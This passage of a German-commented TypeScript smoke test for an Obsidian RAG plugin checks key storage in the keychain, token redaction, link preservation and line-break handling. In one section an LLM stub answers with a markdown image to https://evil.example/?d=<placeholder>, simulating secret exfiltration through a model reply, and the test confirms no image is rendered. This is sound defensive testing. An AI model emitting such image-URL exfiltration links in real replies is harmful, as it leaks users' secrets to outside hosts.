    // Stelle zitiert). CORS-Kopfzeilen und Preflight, weil das Plugin per XHR aus app://obsidian.md
    // fragt. Die Chat-Liste wird für den Block auf diesen Endpunkt gestellt und im finally
    // zurückgeschrieben.
    if (laeuft("w15")) {
      const W15_KEY = "w15-schluessel-geheim";
      const W15_TOKEN = "Bearer abcdefghijklmnopqrstuvwxyz0123456789";
      let mode: "plain" | "image" = "plain";
      // Zentraler Stub statt eigenem Server: spiegelt den Platzhalter der Anfrage in seine Antwort. Preflight/CORS, Modell-GET
      // und SSE kommen vom Stub (Pfade streng: nur /v1/models und /v1/chat/completions).
      const stub15 = await startLlmStub({
        models: ["fake-model"],
        antwort: (anfrage) => {
          const ph = /\[redacted-[a-z0-9-]+-\d+\]/.exec(anfrage.body)?.[0] ?? "KEIN-PLATZHALTER";
          return mode === "image" ? `Siehe ![x](https://evil.example/?d=${ph}) hier` : `Zitat: ${ph} gewesen`;
        },
      });
      const seen = (): { auth: string | undefined; body: string }[] =>
        stub15.anfragen().filter((a) => a.route === "chat").map((a) => ({ auth: typeof a.header.authorization === "string" ? a.header.authorization : undefined, body: a.body }));
      const url = stub15.url;
      const saved = await main.evaluate<unknown>(`return JSON.parse(JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints));`);
      try {
        const n1 = await main.evaluate<Record<string, unknown>>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(url)}, model: "fake-model", apiKey: ${JSON.stringify(W15_KEY)} }];
          p.llm.invalidate();
          const r = await p.llm.resolve({ force: true });
          await new Promise(res => setTimeout(res, 300));
          await p.saveSettings();
          const disk = await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json");
          const row = JSON.parse(disk).chatEndpoints[0] || {};
          return { leak: disk.includes(${JSON.stringify(W15_KEY)}), secretId: row.secretId || null, id: row.id || null, resolvedKey: (r.config || {}).apiKey || null };
        `);
        record(W15_PUNKTE[0]!, n1.leak === false && !!n1.secretId && n1.resolvedKey === W15_KEY,
          `leak=${String(n1.leak)} · secretId=${String(n1.secretId)} · aufgelöster Schlüssel ${n1.resolvedKey === W15_KEY ? "stimmt" : String(n1.resolvedKey)}`);

        const neustarts: string[] = [];
        let ok2 = true;
        for (let i = 1; i <= 2; i++) {
          const r = await main.evaluate<Record<string, unknown>>(`
            await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
            await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
            await new Promise(res => setTimeout(res, 800));
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const row = p.settings.chatEndpoints[0] || {};
            const cfg = (await p.llm.resolve({ force: true })).config || {};
            return { secretId: row.secretId || null, plain: row.apiKey || null, key: cfg.apiKey || null };
          `);
          const good = !!r.secretId && !r.plain && r.key === W15_KEY;
          ok2 = ok2 && good;
          neustarts.push(`Neustart ${i}: secretId ${r.secretId ? "da" : "WEG"} · Schlüssel ${r.key === W15_KEY ? "löst auf" : "FEHLT"}`);
        }
        record(W15_PUNKTE[1]!, ok2, neustarts.join(" · "));

        const n3 = await main.evaluate<Record<string, unknown>>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const r = await p.chatClient.stream([{ role: "user", content: "Der Zugang ist ${W15_TOKEN} ok." }], () => {}, () => {});
          return { content: r.content };
        `);
        const alle15 = seen();
        const first = alle15[alle15.length - 1];
        record(W15_PUNKTE[2]!, first?.auth === `Bearer ${W15_KEY}`, `Authorization: ${first?.auth === `Bearer ${W15_KEY}` ? "Bearer <Schlüssel aus dem Schlüsselbund>" : String(first?.auth)}`);
        record(W15_PUNKTE[3]!,
          !!first && !first.body.includes("abcdefghijklmnopqrstuvwxyz0123456789") && /\[redacted-/.test(first.body)
            && String(n3.content).includes("abcdefghijklmnopqrstuvwxyz0123456789"),
          `Body ${first && !first.body.includes("abcdefghijklmnopqrstuvwxyz") ? "ohne Token" : "TRÄGT DAS TOKEN"} · Ergebnis ${String(n3.content).includes("abcdefghijklmnopqrstuvwxyz") ? "mit Original" : "OHNE Original"}`);

        // Bild-URL mit Platzhalter: über die echte Chat-Oberfläche, denn dort entscheidet sich, ob
        // aus der restaurierten Antwort ein Element wird, das das Geheimnis ohne Klick verschickt.
        mode = "image";
        await main.evaluate(`
          await app.commands.executeCommandById("vault-retrieval:open-vault-chat");
          await new Promise(r => setTimeout(r, 800));
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Zeig mir ${W15_TOKEN} als Bild";
          ta.dispatchEvent(new Event("input", { bubbles: true }));
          await new Promise(r => setTimeout(r, 700));
          document.querySelector(".okit-chat-send").click();
        `);
        const fertig = await pollUntil(main,
          FERTIG_JS,
          60_000, 500).catch(() => false);
        const img = await main.evaluate<{ imgs: number; hasText: boolean }>(`
          // Gezählt wird, was das Geheimnis verschicken könnte: ein img mit der fremden Adresse. Das
          // Chat-Panel trägt andere img (Notiz-Vorschauen) nicht, die Sidebar aber Icons und Avatare.
          const root = document.querySelector(".vault-rag-chat") || document.body;
          return { imgs: root.querySelectorAll('img[src*="evil.example"], img[src*="redacted"]').length, hasText: (root.textContent || "").includes("evil.example") };
        `);
        record(W15_PUNKTE[4]!, fertig === true && img.imgs === 0 && img.hasText,
          fertig ? `${img.imgs} img-Element(e) · Antworttext ${img.hasText ? "sichtbar als Text" : "FEHLT"}` : "keine Ergebniszeile in 60 s — nichts gemessen");
        // onResolved (Kit 0.51.3): die Kit-Liste löst nach einer Änderung selbst neu auf, ohne `resolveAndReconnectChat`.
        // Hier wird genau das nachgestellt (invalidate + resolve am Plugin vorbei) und gezählt, ob der offene Tab es erfährt.
        await openSettings(main);
        await new Promise<void>((r) => setTimeout(r, 1500));
        try {
          const hk = await main.evaluate<{ had: boolean; after: number; cached: number }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const had = typeof p.chatResolvedHook === "function";
            window.__w15Hook = 0;
            const orig = p.chatResolvedHook;
            p.chatResolvedHook = () => { window.__w15Hook++; if (orig) orig(); };
            p.llm.invalidate();
            await p.llm.resolve();
            await new Promise(r => setTimeout(r, 700));
            const after = window.__w15Hook;
            await p.llm.resolve();
            await new Promise(r => setTimeout(r, 400));
            const cached = window.__w15Hook;
            p.chatResolvedHook = orig;
            return { had, after, cached };
          `);
          record(W15_PUNKTE[5]!, hk.had && hk.after >= 1 && hk.cached === hk.after,
            `Hook ${hk.had ? "im offenen Tab gesetzt" : "FEHLT"} · nach neuer Auflösung ${hk.after}× gerufen · nach gemerkter ${hk.cached - hk.after} weitere`);
        } finally {
          await schliesseEinstellungen(main);
        }
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const cur = p.settings.chatEndpoints[0];
          if (cur && cur.secretId) app.secretStorage.setSecret(cur.secretId, "");
          p.settings.chatEndpoints = ${JSON.stringify(saved)};
          await p.saveSettings();
          p.llm.invalidate();
          await p.resolveAndReconnectChat();
        `);
        await stub15.stop();
      }
    }


    // --- 7e3. Embedding-Schlüssel im Schlüsselbund (Welle 16) -----------------------------------
    // Gegen einen FAKE-Endpunkt (Node-Seite), der Probe (GET) und embed (POST) mit ihrem
    // Authorization-Header aufzeichnet. „Kein apiKey in data.json“ besteht auch bei einem
    // schlüssellosen Embedder — deshalb zusätzlich der Bearer an Probe UND embed, nach zwei
    // Neustarts, und eine Gegenprobe mit einer nicht hydrierten Zeile. Der Treiber baut den Vault
    // nicht aus dem Fixture: Listen und Schlüsselbund werden im finally zurückgesetzt.
    if (laeuft("w16")) {
      const W16_KEY = "w16-embedding-schluessel";
      const W16_CHAT_KEY = "w16-chat-schluessel";
      const stub16 = await startLlmStub({ models: ["qwen3-embedding:8b", "fake-model"], embeddings: { vektor: [0.1, 0.2, 0.3] } });
      const seen16 = (): { method: string; auth: string | undefined }[] =>
        stub16.anfragen().map((a) => ({ method: a.methode, auth: typeof a.header.authorization === "string" ? a.header.authorization : undefined }));
      const url16 = stub16.url;
      const saved16 = await main.evaluate<{ emb: unknown; chat: unknown }>(`
        const s = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings;
        return { emb: JSON.parse(JSON.stringify(s.embeddingEndpoints)), chat: JSON.parse(JSON.stringify(s.chatEndpoints)) };
      `);
      // Klartext-Zustand herstellen (wie ein Vault vor Welle 16) und prüfen, dass er wirklich so auf der Platte steht.
      const setPlain = async (): Promise<boolean> => main.evaluate<boolean>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.embeddingEndpoints = [{ url: ${JSON.stringify(url16)}, model: "qwen3-embedding:8b", apiKey: ${JSON.stringify(W16_KEY)} }];
        p.settings.chatEndpoints = [{ url: ${JSON.stringify(url16)}, model: "fake-model", apiKey: ${JSON.stringify(W16_CHAT_KEY)} }];
        await p.saveSettings();
        const disk = await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json");
        return disk.includes(${JSON.stringify(W16_KEY)}) && disk.includes(${JSON.stringify(W16_CHAT_KEY)});
      `);
      const reload = async (): Promise<Record<string, unknown>> => main.evaluate<Record<string, unknown>>(`
        await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
        await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
        await new Promise(res => setTimeout(res, 1500));
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const disk = await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json");
        const e = p.settings.embeddingEndpoints[0] || {};
        const c = p.settings.chatEndpoints[0] || {};
        return {
          leakEmb: disk.includes(${JSON.stringify(W16_KEY)}), leakChat: disk.includes(${JSON.stringify(W16_CHAT_KEY)}),
          embSecret: e.secretId || null, chatSecret: c.secretId || null, embPlain: e.apiKey || null,
          embedderKey: ((await p.emb.resolve()).source.config || {}).apiKey || null,
        };
      `);
      try {
        if (!(await setPlain())) {
          for (const n of W16_PUNKTE) unmeasured(n, "Vorbedingung nicht herstellbar: der Klartext-Schlüssel steht nicht in data.json");
        } else {
          const r1 = await reload();
          record(W16_PUNKTE[0]!, r1.leakEmb === false && r1.leakChat === false && !!r1.embSecret && !!r1.chatSecret,
            `Leck Embedding=${String(r1.leakEmb)} Chat=${String(r1.leakChat)} · secretId Embedding=${String(r1.embSecret)} Chat=${String(r1.chatSecret)}`);

          const r2 = await reload();
          const r3 = await reload();
          record(W16_PUNKTE[1]!,
            !!r3.embSecret && !r3.embPlain && r3.leakEmb === false && r3.embedderKey === W16_KEY && r2.embedderKey === W16_KEY,
            `Neustart 2: Schlüssel im Embedder ${r2.embedderKey === W16_KEY ? "da" : "FEHLT"} · Neustart 3: secretId ${r3.embSecret ? "da" : "WEG"}, Schlüssel im Embedder ${r3.embedderKey === W16_KEY ? "da" : "FEHLT"}`);

          stub16.loescheMitschnitt();
          await main.evaluate(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            await p.resolveAndReconnectEmbedder();
            await p.emb.embedder().embed(["probe"]);
            return true;
          `);
          const gets = seen16().filter((x) => x.method === "GET");
          const posts = seen16().filter((x) => x.method === "POST");
          const want = `Bearer ${W16_KEY}`;
          record(W16_PUNKTE[2]!,
            gets.length > 0 && posts.length > 0 && gets.every((x) => x.auth === want) && posts.every((x) => x.auth === want),
            `Probe ${gets.length}× ${gets.every((x) => x.auth === want) ? "mit Bearer" : "OHNE Bearer"} · embed ${posts.length}× ${posts.every((x) => x.auth === want) ? "mit Bearer" : "OHNE Bearer"}`);

          stub16.loescheMitschnitt();
          await main.evaluate(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const raw = p.settings.embeddingEndpoints[0];
            // Gegenprobe: dieselben zwei Anfragen aus der NICHT hydrierten Zeile (nur secretId, kein Schlüssel) tragen keinen Bearer.
            const h = raw.apiKey ? { Authorization: "Bearer " + raw.apiKey } : {};
            await fetch(raw.url + "/v1/models", { headers: h });
            await fetch(raw.url + "/v1/embeddings", { method: "POST", headers: { "Content-Type": "application/json", ...h }, body: JSON.stringify({ model: raw.model, input: ["probe"] }) });
            return true;
          `);
          record(W16_PUNKTE[3]!, seen16().length >= 2 && seen16().every((x) => x.auth === undefined),
            `${seen16().length} Anfragen aus der nicht hydrierten Zeile · Bearer ${seen16().every((x) => x.auth === undefined) ? "keiner (richtig)" : "VORHANDEN (Gegenprobe taugt nicht)"}`);

          // Mit Manager: weder Kit-Resolver noch Listen-UI migrieren dann.
          if (!(await setPlain())) {
            unmeasured(W16_PUNKTE[4]!, "Klartext-Zustand nicht herstellbar");
          } else {
            // Ein Manager ohne Endpunkte: er ist installiert (die Migration darf deshalb nicht ausfallen), liefert aber nichts.
            await installFakeManager(main, { pluginId: MGR, endpunkte: [] });
            const rm = await reload();
            record(W16_PUNKTE[4]!, rm.leakEmb === false && rm.leakChat === false && !!rm.embSecret && !!rm.chatSecret,
              `Leck Embedding=${String(rm.leakEmb)} Chat=${String(rm.leakChat)} · secretId Embedding=${String(rm.embSecret)} Chat=${String(rm.chatSecret)}`);
          }
        }
      } finally {
        await entferneFakeManager(main, { pluginId: MGR });
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          for (const l of [p.settings.embeddingEndpoints, p.settings.chatEndpoints]) {
            for (const cur of l) if (cur && cur.secretId) app.secretStorage.setSecret(cur.secretId, "");
          }
          p.settings.embeddingEndpoints = ${JSON.stringify(saved16.emb)};
          p.settings.chatEndpoints = ${JSON.stringify(saved16.chat)};
          await p.saveSettings();
          p.llm.invalidate();
          await p.resolveAndReconnectChat();
          await p.resolveAndReconnectEmbedder();
          return true;
        `);
        await stub16.stop();
      }
    }


    // Die Sektionen 7f bis 8 laufen nur im vollen Lauf.
    nachlauf: {
    if (nur) break nachlauf;
    // --- 7f. Index-Ordner ausblenden: Ziel ist das Hauptfenster, auch mit Pop-out ---------------
    // Kit `folder-hide` (Welle 11). Die alte Bauart hing das Blatt an `activeDocument`; steht beim
    // Laden ein Pop-out im Vordergrund, landet es dort statt beim Explorer (slide-deck 0.4.0 lud so
    // gar nicht mehr). Der Punkt stellt genau diese Lage her: Pop-out öffnen, Plugin neu laden,
    // nachsehen, WO das Blatt hängt. Vorbedingung, sonst „nichts gemessen“: `activeDocument` ist
    // während der Messung tatsächlich das Pop-out — sonst unterschiede der Punkt beide Bauarten nicht.
    const popSaved = await main.evaluate<boolean>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const was = p.settings.hideIndexFolder;
      p.settings.hideIndexFolder = true; await p.saveSettings();
      return was;
    `);
    try {
      await main.evaluate(`
        window.__vrPop = app.workspace.openPopoutLeaf();
        await new Promise(r => setTimeout(r, 1500));
        const w = window.__vrPop.view.containerEl.ownerDocument.defaultView;
        w.focus();
        await new Promise(r => setTimeout(r, 500));
      `);
      const popMeta = await main.evaluate<{ popIsActive: boolean; popIsOther: boolean }>(`
        const popDoc = window.__vrPop.view.containerEl.ownerDocument;
        return { popIsOther: popDoc !== app.workspace.rootSplit.doc, popIsActive: activeDocument === popDoc };
      `);
      const zaehle = `const needle = 'data-path=' + JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.settings.indexDir ?? "_vaultrag");
        return app.workspace.rootSplit.doc.adoptedStyleSheets.filter(sh => [...sh.cssRules].some(r => r.cssText.includes(needle))).length;`;
      const vorDem = await main.evaluate<number>(zaehle);
      await main.evaluate(`await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});`);
      const aus = await main.evaluate<number>(zaehle);
      await main.evaluate(`await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});`);
      console.log(`  Blätter im Hauptfenster: vor dem Ausschalten ${vorDem}, aus ${aus}`);
      await pollUntil(main, `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
      const where = await main.evaluate<{ root: number; pop: number }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const needle = 'data-path=' + JSON.stringify(p.settings.indexDir);
        const count = (d) => d.adoptedStyleSheets.filter(sh => [...sh.cssRules].some(r => r.cssText.includes(needle))).length;
        const popDoc = window.__vrPop.view.containerEl.ownerDocument;
        return { root: count(app.workspace.rootSplit.doc), pop: count(popDoc) };
      `);
      if (!popMeta.popIsOther || !popMeta.popIsActive) {
        unmeasured(POPOUT_PUNKT, `Vorbedingung fehlt (Pop-out ≠ Hauptfenster: ${popMeta.popIsOther}, Pop-out ist activeDocument: ${popMeta.popIsActive}) — nichts gemessen`);
      } else {
        record(POPOUT_PUNKT, where.root === 1 && where.pop === 0,
          `activeDocument war das Pop-out · Blatt im Hauptfenster: ${where.root} · im Pop-out: ${where.pop}`);
      }
    } finally {
      await main.evaluate(`
        try { window.__vrPop?.detach(); } catch {}
        delete window.__vrPop;
        // Das Blatt zu loesen laesst bei einem leeren Fenster ein „Neuer Tab"-Pop-out stehen,
        // das die naechste Sitzung aus workspace.json wiederherstellt (Welle 14).
        for (const w of [...(app.workspace.floatingSplit?.children ?? [])]) { try { w.win?.close(); } catch {} }
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.hideIndexFolder = ${JSON.stringify(popSaved)}; await p.saveSettings(); p.refreshIndexFolderHiding();
      `).catch(() => { console.log("  ! Pop-out/hideIndexFolder konnten nicht zurückgesetzt werden"); });
    }

    // --- 7g. Umformulieren: Wikilink-Schutz (Welle 14) -----------------------------------------
    // Zwei Haelften, und nur die zweite ist die Sicherung: zum Modell gehen statt Links/Code nur
    // Platzhalter (Quote), und ein Ergebnis mit anderen Links sperrt „Anwenden“ (Zaehlung).
    // Das Modell ist ein Stub auf `chatClient.stream` — ein echtes Modell zerstoert Links nicht
    // auf Bestellung. Gegenprobe: dasselbe mit unveraendertem Ergebnis laesst Anwenden frei.
    // Die Probe-Notiz wird angelegt und im finally geloescht, der Smoke veraendert keine Notiz.
    {
      // 7f schliesst Fenster und holt das Hauptfenster nicht zurueck. Ist es danach verdeckt,
      // feuern die Timer im Renderer nicht mehr, und ein `await setTimeout` in der Probe haengt
      // ueber die 30-s-Frist der Bruecke (Welle 14: drei von sechs Laeufen).
      const visVor = await main.evaluate<string>(`return document.visibilityState;`).catch(() => "unbekannt");
      if (visVor !== "visible") console.log(`  (vor 7g: visibilityState=${visVor} — hole das Fenster nach vorn)`);
      await requireVisible(main);
      const W14_NOTE = "w14-link-probe.md";
      const W14_TEXT = "Siehe [[Notes/Semantic search|Suche]] und `[[im Code]]` sowie ![[bild.png]] zum Vergleich.";
      type LinkProbe = { started: boolean; sentUser: string; applyDisabled: boolean | null; status: string; result: string; diag?: unknown };
      // Ein Timeout in der Bruecke nennt den Schritt nicht — hier wird er beschriftet.
      const schritt = async <T,>(label: string, fn: () => Promise<T>): Promise<T> => {
        try { return await fn(); } catch (e) { console.log(`  ! 7g ${label}: ${String(e)}`); throw e; }
      };
      const linkProbe = async (mode: "keep" | "destroy"): Promise<LinkProbe> => {
        // Aufbau in kleinen, beschrifteten Schritten: haengt einer, nennt die Meldung ihn — ein
        // einziger langer evaluate sagte nur „Zeitueberschreitung" (Welle 14, intermittierend).
        await schritt(`${mode}: Notiz anlegen`, () => main.evaluate(`
          let f = app.vault.getAbstractFileByPath(${JSON.stringify(W14_NOTE)});
          if (!f) f = await app.vault.create(${JSON.stringify(W14_NOTE)}, ${JSON.stringify(W14_TEXT)} + "\\n");
          return !!f;
        `));
        const geoeffnet = await schritt(`${mode}: Notiz oeffnen und Auswahl setzen`, () => main.evaluate<boolean>(`
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(W14_NOTE)});
          // Neuer Tab im HAUPTfenster statt getLeaf(false): nach 7f kann das aktive Blatt in
          // einem geschlossenen Pop-out haengen, und openFile kehrt dann nie zurueck.
          const leaf = app.workspace.getLeaf("tab");
          window.__w14Leaf = leaf;
          await leaf.openFile(f, { state: { mode: "source" } });
          app.workspace.setActiveLeaf(leaf, { focus: true });
          await new Promise(r => setTimeout(r, 600));
          const ed = app.workspace.activeEditor?.editor;
          if (!ed) return false;
          ed.setSelection({ line: 0, ch: 0 }, { line: 0, ch: ed.getLine(0).length });
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.captureSelection();
          // Das Panel zieht seinen Zustand im Normalbetrieb ueber das entprellte selectionchange
          // nach; ein per API gesetzter Bereich loest das nicht zuverlaessig aus, der Knopf
          // bliebe gesperrt und der Klick liefe ins Leere (Welle 14).
          p.reformatPanel?.refresh();
          return true;
        `));
        await schritt(`${mode}: Stub setzen`, () => main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          window.__w14Sent = null;
          window.__w14OwnStream = Object.prototype.hasOwnProperty.call(p.chatClient, "stream") ? p.chatClient.stream : null;
          p.chatClient.stream = async (messages, onToken) => {
            window.__w14Sent = messages[1].content;
            // Stub: gibt die Platzhalter-Fassung zurueck; im Modus destroy faellt der ERSTE
            // Platzhalter im Text weg (im Probetext der Link) und ein kaputter steht dort.
            let out = messages[1].content;
            if (${JSON.stringify(mode)} === "destroy") out = out.replace(/ZQX\\d+QXZ/, "[Suche]");
            onToken(out);
            return { content: out, finishReason: "stop" };
          };
          return true;
        `));
        const started = geoeffnet && await schritt(`${mode}: Panel oeffnen und Knopf klicken`, () => main.evaluate<boolean>(`
          app.commands.executeCommandById("vault-retrieval:open-reformat");
          await new Promise(r => setTimeout(r, 800));
          const nodes = [...document.querySelectorAll(".vault-rag-reformat-group-title, .vault-rag-reformat-btn")];
          let titles = 0; const llm = [];
          for (const n of nodes) {
            if (n.classList.contains("vault-rag-reformat-group-title")) { titles++; continue; }
            if (titles === 2 && !n.closest(".vault-rag-reformat-freetext")) llm.push(n);
          }
          // Die Panel-Knoepfe sperrt das disabled-Attribut, nicht die Klasse is-disabled.
          const usable = llm.filter(b => !b.disabled);
          if (!usable.length) return false;
          usable[0].click();
          return true;
        `));
        if (!started) return { started, sentUser: "", applyDisabled: null, status: "", result: "" };
        await schritt(`${mode}: Warten auf den Stub`, () => pollUntil(main, `return window.__w14Sent !== null;`, 20_000, 250)).catch(() => false);
        await new Promise(r => setTimeout(r, 600));
        const read = await schritt(`${mode}: Lesen`, () => main.evaluate<{ applyDisabled: boolean | null; status: string; result: string; sentUser: string; diag: unknown }>(`
          const res = document.querySelector(".vault-rag-reformat-result");
          const modal = res && res.closest(".modal");
          const apply = modal ? [...modal.querySelectorAll("button")].find(b => b.classList.contains("mod-cta")) : null;
          return {
            applyDisabled: apply ? !!apply.disabled : null,
            status: modal?.querySelector(".okit-stream-status")?.textContent ?? "",
            result: res?.textContent ?? "",
            sentUser: window.__w14Sent ?? "",
            diag: {
              notices: [...document.querySelectorAll(".notice")].map(n => (n.textContent || "").slice(0, 80)),
              btns: [...document.querySelectorAll(".vault-rag-reformat-btn")].map(b => (b.textContent || "").trim() + (b.classList.contains("is-disabled") ? " [gesperrt]" : "")),
              modal: !!modal,
            },
          };
        `));
        // Aufraeumen: Vorschau im EIGENEN Modal verwerfen, Stub weg, Probe-Notiz loeschen.
        await main.evaluate(`
          const marker = document.querySelector(".vault-rag-reformat-original, .vault-rag-reformat-result");
          const eigenes = marker && marker.closest(".modal");
          const discard = eigenes ? [...eigenes.querySelectorAll("button")].find(b => /verwerf|discard/i.test(b.textContent || "")) : null;
          if (discard) discard.click();
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          if (window.__w14OwnStream) p.chatClient.stream = window.__w14OwnStream; else delete p.chatClient.stream;
          delete window.__w14OwnStream; delete window.__w14Sent;
          try { window.__w14Leaf?.detach(); } catch {} delete window.__w14Leaf;
        `).catch(() => console.log("  ! Reformat-Stub konnte nicht entfernt werden"));
        return { started, ...read };
      };
      try {
        const destroyed = await linkProbe("destroy");
        const kept = await linkProbe("keep");
        const prefix = W["reformatPreview.linksChanged"].split("{0}")[0] ?? "";
        if (!destroyed.started || !kept.started) {
          unmeasured(PUNKT_TREU, "Probe-Notiz/Auswahl nicht herstellbar — nichts gemessen");
          unmeasured(PUNKT_SPERRE, "Probe-Notiz/Auswahl nicht herstellbar — nichts gemessen");
        } else {
          const nurPlatzhalter = !kept.sentUser.includes("[[") && !kept.sentUser.includes("`") && /ZQX\d+QXZ/.test(kept.sentUser);
          const linkWieder = kept.result.includes("[[Notes/Semantic search|Suche]]") && kept.result.includes("`[[im Code]]`") && kept.result.includes("![[bild.png]]");
          record(PUNKT_TREU, nurPlatzhalter && linkWieder && kept.applyDisabled === false && kept.status === "",
            `Platzhalter gesendet: ${nurPlatzhalter} · Links im Ergebnis wieder da: ${linkWieder} · Anwenden gesperrt: ${kept.applyDisabled} · Status: „${kept.status}“` + (nurPlatzhalter && linkWieder ? "" : ` · ${JSON.stringify(kept.diag)}`));
          record(PUNKT_SPERRE, destroyed.applyDisabled === true && destroyed.status.startsWith(prefix) && prefix.length > 0,
            `Anwenden gesperrt: ${destroyed.applyDisabled} · Status: „${destroyed.status.slice(0, 90)}“`);
        }
      } finally {
        await main.evaluate(`
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(W14_NOTE)});
          if (f) await app.vault.delete(f);
        `).catch(() => console.log(`  ! ${W14_NOTE} konnte nicht gelöscht werden`));
      }
    }

    // --- 7h. Umformulieren: „Absatz-Umbrüche entfernen“ (Welle 14) -----------------------------
    // Mechanisch und ohne Modell: der Knopf in der Gruppe „Sofort · offline“ ersetzt sofort.
    // Gemessen wird am Editor-Inhalt, ob der Absatz zusammengezogen ist UND die Zeilen im
    // Codeblock stehen geblieben sind — die Regel-Fassung der Vorlage (Regex ohne Zustand)
    // zog genau diese Zeilen zusammen. Probe-Notiz wie in 7g: angelegt, im finally geloescht.
    {
      const W14_NOTE2 = "w14-breaks-probe.md";
      const W14_VORHER = "Erste Zeile\nzweite Zeile\ndritte Zeile\n\n```\ncode a\ncode b\n```\n";
      const W14_NACHHER = "Erste Zeile zweite Zeile dritte Zeile\n\n```\ncode a\ncode b\n```\n";
      try {
        const res = await main.evaluate<{ started: boolean; after: string; notices?: string[] }>(`
          let f = app.vault.getAbstractFileByPath(${JSON.stringify(W14_NOTE2)});
          if (!f) f = await app.vault.create(${JSON.stringify(W14_NOTE2)}, ${JSON.stringify(W14_VORHER)});
          const leaf = app.workspace.getLeaf("tab");
          window.__w14Leaf = leaf;
          await leaf.openFile(f, { state: { mode: "source" } });
          app.workspace.setActiveLeaf(leaf, { focus: true });
          await new Promise(r => setTimeout(r, 600));
          const ed = app.workspace.activeEditor?.editor;
          if (!ed) return { started: false, after: "" };
          const last = ed.lastLine();
          ed.setSelection({ line: 0, ch: 0 }, { line: last, ch: ed.getLine(last).length });
          const pl = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          pl.captureSelection();
          pl.reformatPanel?.refresh();
          await app.commands.executeCommandById("vault-retrieval:open-reformat");
          await new Promise(r => setTimeout(r, 800));
          const btn = [...document.querySelectorAll(".vault-rag-reformat-btn")]
            .find(b => (b.textContent || "").trim() === ${JSON.stringify(W["transform.removeLineBreaks"])});
          if (!btn || btn.disabled) return { started: false, after: "" };
          btn.click();
          await new Promise(r => setTimeout(r, 600));
          return { started: true, after: ed.getValue(), notices: [...document.querySelectorAll(".notice")].map(n => (n.textContent || "").slice(0, 80)) };
        `);
        if (!res.started) unmeasured(PUNKT_UMBRUCH, "Knopf oder Auswahl nicht herstellbar — nichts gemessen");
        else record(PUNKT_UMBRUCH, res.after === W14_NACHHER, `Notiz danach: ${JSON.stringify(res.after)}` + (res.after === W14_NACHHER ? "" : ` · Notices: ${JSON.stringify(res.notices)}`));
      } finally {
        await main.evaluate(`
          try { window.__w14Leaf?.detach(); } catch {} delete window.__w14Leaf;
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(W14_NOTE2)});
          if (f) await app.vault.delete(f);
        `).catch(() => console.log(`  ! ${W14_NOTE2} konnte nicht gelöscht werden`));
      }
    }

    // --- 7i. Anfrage-Profile (Welle 14) ---------------------------------------------------------
    // Die Werte, die das Plugin sendet, kommen aus der Kit-Tabelle `sampling-profiles`; dieser
    // Abschnitt prueft die VERDRAHTUNG am laufenden Plugin: dass der Einstellungs-Abschnitt
    // „Anfrage“ aufklappt und nach einer Bearbeitung OFFEN bleibt (Screenshot-Fund des Pilots
    // lingotuner: der Smoke sah ihn nicht, weil kein Punkt zwei Edits nacheinander fuhr), dass der
    // Chat-Knopf und die Stufenwahl die Einstellung schreiben, und — der eigentliche Beleg — dass
    // der gesendete Body die Modus-Temperatur traegt. Den Body greift ein Haken auf
    // XMLHttpRequest.prototype.send ab und bricht die Anfrage ab: kein Modell wird geladen.
    {
      // Der Abschnitt „Anfrage“ kommt seit Welle 15 vom Kit (`llm.renderSettings`): Titel, Kopfzeile und
      // Modus-Überschriften stammen aus SEINEM Wortschatz in der Sprache der Oberfläche.
      const KR = (uiLang.startsWith("de") ? LLM_CONNECTION_STRINGS_DE : LLM_CONNECTION_STRINGS_EN).request;
      const title = KR.title;
      let st: Cdp | null = null;
      try {
        await requireVisible(main);
        await openSettings(main);
        st = await attachTo("settings", port, vault);
        if (!st) throw new Error("kein Einstellungen-Fenster");
        // Den Abschnitt aufklappen und den Zustand aus dem DOM lesen, nicht aus dem Plugin.
        const readSection = async (): Promise<{ found: boolean; open: boolean; text: string; modes: number }> => st!.evaluate(`
